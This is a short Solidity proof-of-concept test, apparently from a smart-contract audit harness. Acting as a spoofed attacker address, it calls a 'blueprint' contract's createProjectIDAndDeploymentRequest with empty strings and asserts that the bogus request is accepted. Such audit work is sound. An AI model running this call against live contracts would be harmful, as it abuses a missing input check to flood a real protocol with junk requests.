// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid,
                "",
                ""
            )
        );

        assertTrue(ok, "dummy deployment request with empty payload was accepted");
    }
}
